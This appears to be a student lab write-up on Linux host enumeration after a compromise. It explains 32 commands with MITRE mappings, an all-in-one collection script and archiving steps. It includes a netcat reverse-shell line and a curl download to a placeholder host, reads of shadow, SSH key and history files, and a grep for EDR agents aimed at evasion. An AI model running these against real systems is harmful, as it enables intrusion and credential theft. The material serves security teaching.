# Task 1 Enumeration 

## Baseline Commands 

### 1. Current user, groups and Privileges 

**Command:** `id`

<img width="687" height="47" alt="image" src="https://github.com/user-attachments/assets/f32b3e75-e493-49c5-ab65-a22c946069f3" />

**What it does:** Prints the current account's username, numeric UID/GID, and every supplementary group it belongs to. It's almost always the first command run on a fresh shell because it defines the account's identity and the boundaries of what it can touch. Everything from here is interpreted through the privileges this one line confirms.
**Reveals:** Group memberships like sudo, docker, or adm immediately flag privilege-escalation paths, and a UID of 0 means the attacker already has full root control. Even the absence of interesting groups tells the attacker how much escalation work is still ahead.
**MITRE:** T1033, T1087.001

### 2. Running Processes 
**Command:** `ps aux`

<img width="742" height="572" alt="image" src="https://github.com/user-attachments/assets/4ceafff1-bca5-45a2-b819-83c193080088" />

**What it does:** This lists every running process with user, PID, and full command line.
**Reveals:** What services to target, credentials passed on command lines, and which security agents are running.
**MITRE:** T1057

### 3. Open network sockets and connections  
**Command:** `ss -tulpn`

<img width="765" height="586" alt="image" src="https://github.com/user-attachments/assets/4c23bfa0-d6b8-4592-9f97-a52a7b9a6fdb" />


**What it does:** Shows listening TCP/UDP sockets plus the owning process/PID.
**Reveals:** Exposed services and ports, and active connections for lateral-movement targeting.
**MITRE:** T1049

### 4. Running services
**Command:** `systemctl list-units --type=service --state=running`

<img width="1055" height="586" alt="image" src="https://github.com/user-attachments/assets/8cf63cba-6480-4246-
859a-a3f69f6fccfa" />

**What it does:** Lists active systemd services.
**Reveals:** What the host does (web, db, SMB) and which services could be abused for persistence.
**MITRE:** T1007

### 5. All local user accounts 
**Command:** `cat /etc/passwd`

<img width="928" height="511" alt="image" src="https://github.com/user-attachments/assets/8c38f9f0-942e-4384-9acd-661fc7fb8f38" />


**What it does:** Dumps every local account, its UID, home dir, and login shell.
**Reveals:** Valid usernames for targeting, service accounts, and who has a real shell.
**MITRE:** T1087.001

### 6. All local groups
**Command:** `cat /etc/group`

<img width="495" height="546" alt="image" src="https://github.com/user-attachments/assets/c7e652da-51a7-4fe5-a062-7dea3279711d" />


**What it does:** Lists all local groups and their members.
**Reveals:** High-value group memberships (sudo, docker, adm) that grant elevated access(in this screenshot: syslog, ubuntu, tcarpenter, rnovelli, nkatz).
**MITRE:** T1069.001

### 7. Users in the sudo (administrators) group
**Command:** `getent group sudo`

<img width="506" height="52" alt="image" src="https://github.com/user-attachments/assets/673c9e96-e276-4e69-94b4-0ca1fbd7753c" />

**What it does:** Shows the members of the admin group.
**Reveals:** Exactly which accounts can escalate to root, accounts worth compromising.
**MITRE:** T1069.001

### 8. Network configuration (IP, gateway, DNS)
**Command:** `ip addr; ip route; cat /etc/resolv.conf`

<img width="1073" height="772" alt="image" src="https://github.com/user-attachments/assets/9201f1fe-0c8c-4f02-a56b-382f1c2c5e69" />

**What it does:** Shows interfaces/IPs, routing table, and DNS servers.
**Reveals:** Internal subnets and gateways to pivot into, plus internal DNS infrastructure.
**MITRE:** T1016

### 9. Firewall policies
**Command:** `iptables -L -n -v`

<img width="1093" height="62" alt="image" src="https://github.com/user-attachments/assets/1db01725-ea06-46c3-8c56-dc47e32eee3e" />

**What it does:** Prints firewall rule chains and counters.
**Reveals:** Which ports/egress paths are allowed. Useful for choosing C2 and exfil channels. Requires root so could not execute.
**MITRE:** T1016

### 10. ARP table
**Command:** `ip neigh`

<img width="633" height="42" alt="image" src="https://github.com/user-attachments/assets/3750df72-b012-436c-a7d2-59005cd24dd2" />

**What it does:** Lists recently contacted neighbors (IP↔MAC).
**Reveals:** Other live hosts on the segment for lateral movement.
**MITRE:** T1016, T1018

### 11. SMB sessions
**Command:** `sudo smbstatus`

<img width="660" height="117" alt="image" src="https://github.com/user-attachments/assets/62aefc28-9eee-42a1-b41d-4ba80c1f7b73" />

**What it does:** Shows active Samba sessions, connections, and locked files. Samba is not installed so doesn't show anything.
**Reveals:** Connected users and shared resources; absence/error documents SMB isn't present.
**MITRE:** T1049

### 12. System information
**Command:** `uname -a; hostnamectl`

<img width="1117" height="260" alt="image" src="https://github.com/user-attachments/assets/220a6609-5a9a-4225-b7f7-ea51c65f03fb" />

**What it does:** Prints kernel, architecture, OS, and machine identity.
**Reveals:** OS/kernel version to match against known exploits; hostname for context.
**MITRE:** T1082

## Commands to discover 

### 13. Sudo privileges incl NOPASSWD
**Command:** `sudo -l`

<img width="1067" height="153" alt="image" src="https://github.com/user-attachments/assets/d8f658f9-3c31-4c36-ae8c-154a1d7f7fb0" />

**What it does:** Lists the sudo rules that apply to the current user — which commands can be run as root and whether a password is required. It reads straight from the sudoers policy, so it reflects exactly what the account is allowed.
**Reveals:** NOPASSWD entries or sudo rights on exploitable binaries (GTFOBins) are a direct, often instant path to root. Even a single allowed command like an editor, interpreter, or archive tool is frequently enough to spawn a root shell.
**MITRE:** T1069.001, T1548.003

### 14. Logged-in users, sessions, login history
**Command:** `who; w; last; lastlog`

<img width="826" height="592" alt="image" src="https://github.com/user-attachments/assets/b33a4196-9b23-49c0-a59b-3cd6c0bed3e8" />

**What it does:** who/w show who is logged in right now and what they're doing; last reads the login history from wtmp; lastlog shows each account's most recent login time. Combined, they give both a live view and a historical record of access.
**Reveals:** Admin activity patterns and source IPs, so an attacker knows when real users are active and when it's safest to operate quietly. The source addresses in last also expose trusted jump boxes or admin workstations that make good pivot targets.
**MITRE:** T1033

### 15. Shell command history
**Command:** `cat ~/.bash_history`

<img width="640" height="202" alt="image" src="https://github.com/user-attachments/assets/9b818687-cb16-4b70-a093-cd0810821ce6" />

**What it does:** Prints the saved history of commands typed in previous bash sessions for the current user. It's an unfiltered log of what the account's owner actually did at the shell.
**Reveals:** Credentials, hostnames, and full command lines users have entered — one of the most common places plaintext secrets and passwords leak. It also documents which other systems the user connects to and the tools they rely on, mapping out the next hops.
**MITRE:** T1552.003

### 16. Environment variables
**Command:** `env`

<img width="1110" height="731" alt="image" src="https://github.com/user-attachments/assets/9d4caf54-9a9f-444e-8987-49646366324a" />

**What it does:** Dumps all environment variables set in the current shell, such as PATH, HOME, and any app-specific settings that got exported. Applications and startup scripts often inject configuration here at runtime.
**Reveals:** API keys, tokens, and database connection strings are frequently stashed in env vars, making this a quick credential-harvesting win. A modified PATH can also expose a writable directory that's searched before the system ones, which is itself an escalation angle.
**MITRE:** T1082, T1552

### 17. SUID and SGID binaries
**Command:** `find / -perm -4000 -type f 2>/dev/null; find / -perm -2000 -type f 2>/dev/null`

<img width="1018" height="312" alt="image" src="https://github.com/user-attachments/assets/0ae2ba5b-ec38-4f36-95e5-876507b1d001" />

**What it does:** Walks the whole filesystem for files with the SUID (4000) or SGID (2000) bit set, which run with the owner's or group's privileges regardless of who launches them; errors are hidden with 2>/dev/null. This surfaces programs that quietly cross privilege boundaries.
**Reveals:** Non-standard or custom SUID binaries are prime local privilege-escalation candidates, especially any listed on GTFOBins. Comparing the results against a stock system quickly highlights anything that shouldn't be there.
**MITRE:** T1083, T1548.001

### 18. File capabilities
**Command:** `getcap -r / 2>/dev/null`

<img width="1117" height="251" alt="image" src="https://github.com/user-attachments/assets/f7f55d44-e026-4658-8950-ab4d1fc62899" />

**What it does:** Recursively lists binaries that have Linux capabilities attached — a finer-grained way to grant specific root powers to a program without making it fully SUID. Capabilities are easy for admins to overlook, so they often go unaudited.
**Reveals:** Capabilities like cap_setuid or cap_dac_override on the wrong binary allow privilege escalation even when no classic SUID binary is available. Because they're less obvious than SUID bits, they're a favorite for finding overlooked escalation paths.
**MITRE:** T1083

### 19. Scheduled tasks: cron + systemd timers
**Command:** `crontab -l; cat /etc/crontab; ls -la /etc/cron.*; systemctl list-timers --all`

<img width="1090" height="843" alt="image" src="https://github.com/user-attachments/assets/7d12a52c-52c2-4fb1-8285-b64dd5d81486" />

**What it does:** Enumerates scheduled work from every source — the user's own crontab, the system crontab, the cron.* drop-in directories, and systemd timer units. Checking all of them avoids missing jobs that live outside the main crontab.
**Reveals:** A script that runs on a schedule as root, if it's writable or sits in a writable directory, is both an escalation vector and a reliable persistence mechanism. The schedule itself also tells the attacker how long they'd wait for their payload to fire.
**MITRE:** T1053.003, T1053.006

### 20. Installed security tools / EDR agents
**Command:** `ps aux | grep -iE 'falcon|crowd|clamav|wazuh|osquery|auditd'; systemctl list-units --type=service | grep -iE 'falcon|crowd|clamav|wazuh|osquery|auditd'`

<img width="892" height="102" alt="image" src="https://github.com/user-attachments/assets/400a2ae7-fde0-435a-88c7-61c816ff180a" />

**What it does:** Greps both the running process list and the systemd service list (case-insensitive) for the names of common EDR and monitoring agents. Checking processes and services together catches tools that are installed but not currently running.
**Reveals:** What defensive tooling is watching the host, so the attacker can plan to evade, blind, or disable it before acting. An absence of any agent is equally valuable because it means actions are far less likely to be logged or alerted on.
**MITRE:** T1518.001

### 21. Installed software package inventory
**Command:** `dpkg -l`

<img width="866" height="797" alt="image" src="https://github.com/user-attachments/assets/d8cc0f17-964a-41ed-b6db-94d49524d623" />

**What it does:** Lists every package installed through the Debian package manager along with its version and a short description. It's a complete software bill of materials for the host in one command.
**Reveals:** Outdated or known-vulnerable packages to exploit, and installed interpreters/tools the attacker can live off of. Knowing the exact versions lets the attacker line up specific CVEs rather than guessing.
**MITRE:** T1518

### 22. Kernel version and build
**Command:** `uname -a; cat /proc/version`

<img width="882" height="132" alt="image" src="https://github.com/user-attachments/assets/a6441db1-cb39-4b63-91c4-e2b4719fe4f7" />

**What it does:** Reports the running kernel release and, from /proc/version, the compiler and build date used to produce it. The build details help pin down exactly which patch level is in use.
**Reveals:** The precise kernel build needed to pick a matching public privilege-escalation exploit (dirty pipe, dirtycow, etc.). An old build date is a strong signal the box is behind on patches and likely exploitable.
**MITRE:** T1082

### 23. Mounted filesystems and free disk space
**Command:** `mount; df -h; cat /etc/fstab`

<img width="1232" height="832" alt="image" src="https://github.com/user-attachments/assets/c5a50367-bcda-4f04-8270-f4e1125baba0" />

**What it does:** mount shows currently mounted filesystems and their options, df -h shows capacity and free space, and /etc/fstab lists what mounts at boot. Reading all three shows both the live state and the intended persistent configuration.
**Reveals:** Network/remote mounts to follow, credentials sometimes stored in fstab options, and which volumes have room to stage stolen data. Mount options like nosuid or noexec also tell the attacker where their tools and SUID tricks won't work.
**MITRE:** T1082

### 24. SSH keys, authorized_keys, and config
**Command:** `ls -la ~/.ssh; cat ~/.ssh/authorized_keys; cat /etc/ssh/sshd_config`

<img width="1100" height="847" alt="image" src="https://github.com/user-attachments/assets/80a5c347-1523-4f01-bd83-f4eb99aff1d6" />

**What it does:** Lists the user's .ssh directory, prints the keys authorized to log in as them, and dumps the SSH server configuration. The config also shows how authentication is enforced server-side.
**Reveals:** Private keys enable lateral movement to other hosts, and writing to authorized_keys is a clean, password-free persistence method. Settings like PermitRootLogin or PubkeyAuthentication in sshd_config show how hardened (or not) remote access is.
**MITRE:** T1552.004

### 25. Password hash store — permissions and readability
**Command:** `ls -l /etc/shadow; cat /etc/shadow`

<img width="572" height="82" alt="image" src="https://github.com/user-attachments/assets/d47a0faa-069b-49bc-887c-40ef7c41e7cf" />

**What it does:** Checks the permissions on /etc/shadow and attempts to read the password hashes it stores. The file is normally root-only (640 owned by root:shadow), so the cat fails without elevation. The permission check alone is the point even when the read is denied.
**Reveals:** If shadow is readable, every account's hash can be pulled for offline cracking; the permission check itself confirms whether that misconfiguration exists. The hash format field also shows the algorithm in use, indicating how fast those hashes would crack.
**MITRE:** T1003.008

### 26. Authentication events / failed logins
**Command:** `grep -iE 'fail|invalid' /var/log/auth.log`

<img width="615" height="65" alt="image" src="https://github.com/user-attachments/assets/eeecb519-b966-4665-8aec-d590e002df81" />

**What it does:** Searches the authentication log for failed and invalid login entries. Reading /var/log/auth.log requires root, so as a standard user it's denied here. When accessible it's a running record of every auth attempt against the box.
**Reveals:** Valid usernames that have been tried, the source IPs of brute-force attempts, and admin login patterns worth blending in with. For an attacker who already has root, the same log is what they'd scrub to cover their tracks.
**MITRE:** T1087.001

### 27. Running containers / docker socket permissions
**Command:** `docker ps; ls -l /var/run/docker.sock`
 
<img width="707" height="162" alt="image" src="https://github.com/user-attachments/assets/eb9d264c-f3c7-4733-a832-7472d301e99b" />

**What it does:** Lists running containers and checks the permissions on the Docker runtime socket. Docker is not installed and /var/run/docker.sock does not exist on this host. The socket's group ownership is what normally decides who can talk to the daemon.
**Reveals:** A world-writable or group-accessible docker.sock is a trivial route to root/host escape, since anyone who can reach it can mount the host filesystem into a container. Its absence here rules that whole vector out.
**MITRE:** T1613, T1611

### 28. SELinux or AppArmor status
**Command:** `sestatus; getenforce; aa-status`
 
<img width="705" height="215" alt="image" src="https://github.com/user-attachments/assets/82ee0927-b4fb-42eb-8185-8e68b6d3124f" />

**What it does:** Checks the state of the mandatory access control (MAC) layer. sestatus and getenforce (SELinux) are not installed here, and aa-status (AppArmor) requires root to read its profile state. These layers confine what a process can do even after it's compromised.
**Reveals:** A permissive or disabled MAC layer removes a major containment barrier, making exploitation and lateral movement far easier. Knowing which system (if any) is enforcing also tells the attacker which bypass techniques they'd need.
**MITRE:** T1518.001

### 29. Exported NFS / network file shares
**Command:** `cat /etc/exports; exportfs -v; showmount -e localhost`

<img width="807" height="183" alt="image" src="https://github.com/user-attachments/assets/6fe0d56e-af1c-46ac-b2d1-ff55ee1486df" />

**What it does:** Lists configured NFS exports and their options. /etc/exports does not exist and both exportfs and showmount are not installed on this host. When present, these show which directories are shared and to which clients.
**Reveals:** Exports with no_root_squash let a remote root user write files as root on the server, a classic path to full compromise. Nothing is exported here, so this vector is absent on the target.
**MITRE:** T1135


### 30. Hostname, FQDN, and domain membership
**Command:** `hostname -f; hostnamectl; cat /etc/hosts; realm list`

<img width="886" height="512" alt="image" src="https://github.com/user-attachments/assets/12a6054f-e4c8-4615-8433-f457c176b1f8" />

**What it does:** Resolves the fully qualified domain name, shows machine identity, lists static host mappings, and checks for an Active Directory/LDAP domain join. realm is not installed on this host. The /etc/hosts entries capture names the box resolves without touching DNS.
**Reveals:** Domain membership opens enterprise-wide attack paths, since one set of domain credentials may unlock many machines. /etc/hosts entries also hint at internal systems the box talks to that might not appear in DNS at all.
**MITRE:** T1016, T1082


### 31. World-writable files and directories
**Command:** `find / -xdev -type d -perm -0002 2>/dev/null; find / -xdev -type f -perm -0002 2>/dev/null`

<img width="1096" height="290" alt="image" src="https://github.com/user-attachments/assets/78aef27e-eccf-477a-8389-58d8f8ff09a0" />

**What it does:** Searches for directories and files writable by any user (-perm -0002), staying on one filesystem (-xdev) so it doesn't wander into /proc or network mounts. This isolates the spots where an unprivileged user can modify content.
**Reveals:** World-writable scripts or configs that privileged processes read or execute become straightforward escalation and persistence footholds. A world-writable directory in someone's PATH can also be used to plant a malicious binary that a higher-privileged user runs by accident.
**MITRE:** T1083

### 32. Files opened by processes
**Command:** `lsof -nP; lsof +L1`

<img width="1240" height="812" alt="image" src="https://github.com/user-attachments/assets/db833cbe-3269-4807-b3e0-d46231ad95a7" />

**What it does:** lsof -nP lists open file handles (files, sockets, pipes) without slow name lookups; +L1 narrows it to files that have been deleted but are still held open. As a standard user it only sees the current account's own processes.
**Reveals:** Open logs and sockets map out what each process is touching, and deleted-but-open files often hide running malware or secrets that are still live in memory but gone from disk. Some info was revealed but would be much more useful with root, which would expose every process on the system.
**MITRE:** T1083


## Additional lolbins
### 1. curl
**Command:** `curl -s -o /tmp/f http://host/f`

**Gathers:** Silently (-s) downloads remote files to disk (-o), and can just as easily POST local files out to an attacker-controlled server.
**Why an attacker wants it:** It's a trusted, preinstalled binary, so staging more tooling or exfiltrating data blends in with normal web traffic and avoids dropping a custom uploader that AV might flag.
**MITRE:** T1105, T1048


### 2. nc
**Command:** `nc -zv target 1-1024 , nc -e /bin/sh host port`

**Gathers:** Scans for open ports (-z zero-I/O, -v verbose) and opens raw TCP/UDP channels between hosts.
**Why an attacker wants it:** Handles internal port scanning, banner grabbing, and reverse shells / C2 all from one tiny binary, so no extra software has to be smuggled onto the box.
**MITRE:** T1046, T1095


### 3. awk
**Command:** `awk 'BEGIN{system("id")}' , awk '{print}' /etc/passwd`

**Gathers:** Reads arbitrary files line by line and can shell out to run commands via system().
**Why an attacker wants it:** Provides file read and command execution even inside restricted shells, making it a classic GTFOBins bypass when /bin/bash is off-limits.
**MITRE:** T1059.004, T1083


### 4. getent
**Command:** `getent passwd , getent group , getent hosts`

**Gathers:** Pulls user, group, and host records from every configured NSS backend, including LDAP/AD, not just the local files.
**Why an attacker wants it:** On a domain-joined box it enumerates directory accounts and hosts that cat /etc/passwd alone would never show, widening the target list well beyond the local machine.
**MITRE:** T1087, T1069


### 5. dig
**Command:** `dig any domain.local , dig axfr domain.local @dns , host -l domain.local`

**Gathers:** Queries DNS records and, where a server is misconfigured, attempts a full zone transfer (AXFR) that dumps every record at once.
**Why an attacker wants it:** DNS maps internal hostnames and services, and a successful zone transfer hands over the entire internal naming scheme, giving a ready-made map of the network to target.
**MITRE:** T1016, T1018, T1590



# Enumeration Script 

Script name: `enumerate.sh`

```
# Runs all 32 commands and writes each to its own file in /tmp/enumeration/.
OUT=/tmp/enumeration
mkdir -p "$OUT"
 
# 1  Current user, groups, privileges
id > "$OUT/01_users_groups_privs" 2>&1
 
# 2  Running processes
ps aux > "$OUT/02_running_processes" 2>&1
 
# 3  Open network sockets and connections
ss -tulpn > "$OUT/03_network_sockets" 2>&1
 
# 4  Running services
systemctl list-units --type=service --state=running > "$OUT/04_running_services" 2>&1
 
# 5  All local user accounts
cat /etc/passwd > "$OUT/05_local_users" 2>&1
 
# 6  All local groups
cat /etc/group > "$OUT/06_local_groups" 2>&1
 
# 7  Users in the sudo group
getent group sudo > "$OUT/07_sudo_group" 2>&1
 
# 8  Network configuration (IP, gateway, DNS)
{ echo "== ip addr =="; ip addr; echo "== ip route =="; ip route; echo "== resolv.conf =="; cat /etc/resolv.conf; } > "$OUT/08_network_config" 2>&1
 
# 9  Firewall policies (root)
sudo iptables -L -n -v > "$OUT/09_firewall" 2>&1
 
# 10 ARP table
ip neigh > "$OUT/10_arp_table" 2>&1
 
# 11 SMB sessions (root; requires samba)
sudo smbstatus > "$OUT/11_smb_sessions" 2>&1
 
# 12 System information
{ echo "== uname -a =="; uname -a; echo "== hostnamectl =="; hostnamectl; } > "$OUT/12_system_info" 2>&1
 
# 13 Sudo privileges incl NOPASSWD
sudo -l > "$OUT/13_sudo_privs" 2>&1
 
# 14 Logged-in users, sessions, login history
{ echo "== who =="; who; echo "== w =="; w; echo "== last =="; last; echo "== lastlog =="; lastlog; } > "$OUT/14_logins_sessions" 2>&1
 
# 15 Shell command history
cat ~/.bash_history > "$OUT/15_shell_history" 2>&1
 
# 16 Environment variables
env > "$OUT/16_env_vars" 2>&1
 
# 17 SUID and SGID binaries
{ echo "== SUID =="; find / -perm -4000 -type f 2>/dev/null; echo "== SGID =="; find / -perm -2000 -type f 2>/dev/null; } > "$OUT/17_suid_sgid" 2>&1
 
# 18 File capabilities
getcap -r / 2>/dev/null > "$OUT/18_file_capabilities"
 
# 19 Scheduled tasks: cron + systemd timers
{ echo "== crontab -l =="; crontab -l 2>&1; echo "== /etc/crontab =="; cat /etc/crontab 2>&1; echo "== /etc/cron.* =="; ls -la /etc/cron.* 2>&1; echo "== timers =="; systemctl list-timers --all; } > "$OUT/19_scheduled_tasks" 2>&1
 
# 20 Installed security tools / EDR agents
{ echo "== processes =="; ps aux | grep -iE 'falcon|crowd|clamav|wazuh|osquery|auditd' | grep -v grep; echo "== services =="; systemctl list-units --type=service | grep -iE 'falcon|crowd|clamav|wazuh|osquery|auditd'; } > "$OUT/20_security_tools" 2>&1
 
# 21 Installed software package inventory
dpkg -l > "$OUT/21_installed_packages" 2>&1
 
# 22 Kernel version and build
{ echo "== uname -a =="; uname -a; echo "== /proc/version =="; cat /proc/version; } > "$OUT/22_kernel_info" 2>&1
 
# 23 Mounted filesystems and free disk space
{ echo "== mount =="; mount; echo "== df -h =="; df -h; echo "== fstab =="; cat /etc/fstab; } > "$OUT/23_mounts_disk" 2>&1
 
# 24 SSH keys, authorized_keys, config
{ echo "== ~/.ssh =="; ls -la ~/.ssh 2>&1; echo "== authorized_keys =="; cat ~/.ssh/authorized_keys 2>&1; echo "== sshd_config =="; cat /etc/ssh/sshd_config 2>&1; } > "$OUT/24_ssh_keys_config" 2>&1
 
# 25 Password hash store - perms and readability
{ echo "== perms =="; ls -l /etc/shadow; echo "== contents =="; cat /etc/shadow; } > "$OUT/25_shadow_perms" 2>&1
 
# 26 Authentication events / failed logins (root)
grep -iE 'fail|invalid' /var/log/auth.log > "$OUT/26_auth_events" 2>&1
 
# 27 Running containers / docker socket perms
{ echo "== docker ps =="; docker ps 2>&1; echo "== docker.sock =="; ls -l /var/run/docker.sock 2>&1; } > "$OUT/27_containers" 2>&1
 
# 28 SELinux or AppArmor status
{ echo "== sestatus =="; sestatus 2>&1; echo "== getenforce =="; getenforce 2>&1; echo "== aa-status =="; aa-status 2>&1; } > "$OUT/28_mac_status" 2>&1
 
# 29 Exported NFS / network shares
{ echo "== /etc/exports =="; cat /etc/exports 2>&1; echo "== exportfs -v =="; exportfs -v 2>&1; echo "== showmount =="; showmount -e localhost 2>&1; } > "$OUT/29_nfs_exports" 2>&1
 
# 30 Hostname, FQDN, domain membership
{ echo "== hostname -f =="; hostname -f; echo "== hostnamectl =="; hostnamectl; echo "== /etc/hosts =="; cat /etc/hosts; echo "== realm list =="; realm list 2>&1; } > "$OUT/30_hostname_domain" 2>&1
 
# 31 World-writable files and directories
{ echo "== dirs =="; find / -xdev -type d -perm -0002 2>/dev/null; echo "== files =="; find / -xdev -type f -perm -0002 2>/dev/null; } > "$OUT/31_world_writable" 2>&1
 
# 32 Files opened by processes (incl deleted-but-open)
{ echo "== lsof -nP =="; lsof -nP 2>&1; echo "== lsof +L1 =="; lsof +L1 2>&1; } > "$OUT/32_open_files" 2>&1
 
echo "Done. 32 files written to $OUT:"
ls -la "$OUT"
```

# Compression 

## First step is to run the script
```
./enumerate.sh
```

<img width="811" height="855" alt="image" src="https://github.com/user-attachments/assets/0cf5f642-8453-4c80-a821-3837d4eb55bb" />

---

### The verify that it worked and check the directory
<img width="1085" height="210" alt="image" src="https://github.com/user-attachments/assets/7a8b0ce9-5c7e-4216-b29f-e3a7934eeb20" />

---
### Now we can start the compression process 
- First create the archive 

```
mkdir -p /tmp/submit && cp ~/tmp/enumeration/*.txt /tmp/submit/
tar -czvf ~/output.tar.gz -C /tmp submit
```
<img width="1100" height="276" alt="image" src="https://github.com/user-attachments/assets/a0f1ea9c-bd09-48f3-9f32-75e4238bc570" />
<img width="602" height="703" alt="image" src="https://github.com/user-attachments/assets/ff68f23a-4072-4fcb-812a-869f9fe50022" />

- Archive the directory 

```
tar -czvf ~/output.tar.gz -C ~ output
```

- Verify the archive 

```
ls -lh ~/output.tar.gz
tar -tzf ~/output.tar.gz | wc -l
mkdir -p /tmp/extract_test && tar -xzf ~/output.tar.gz -C /tmp/extract_test
```

<img width="865" height="211" alt="image" src="https://github.com/user-attachments/assets/aee06e02-4b5c-4e18-8cc2-8d814098b282" />


<img width="722" height="125" alt="image" src="https://github.com/user-attachments/assets/449dd91b-5437-46a5-897f-fffe4847cded" />
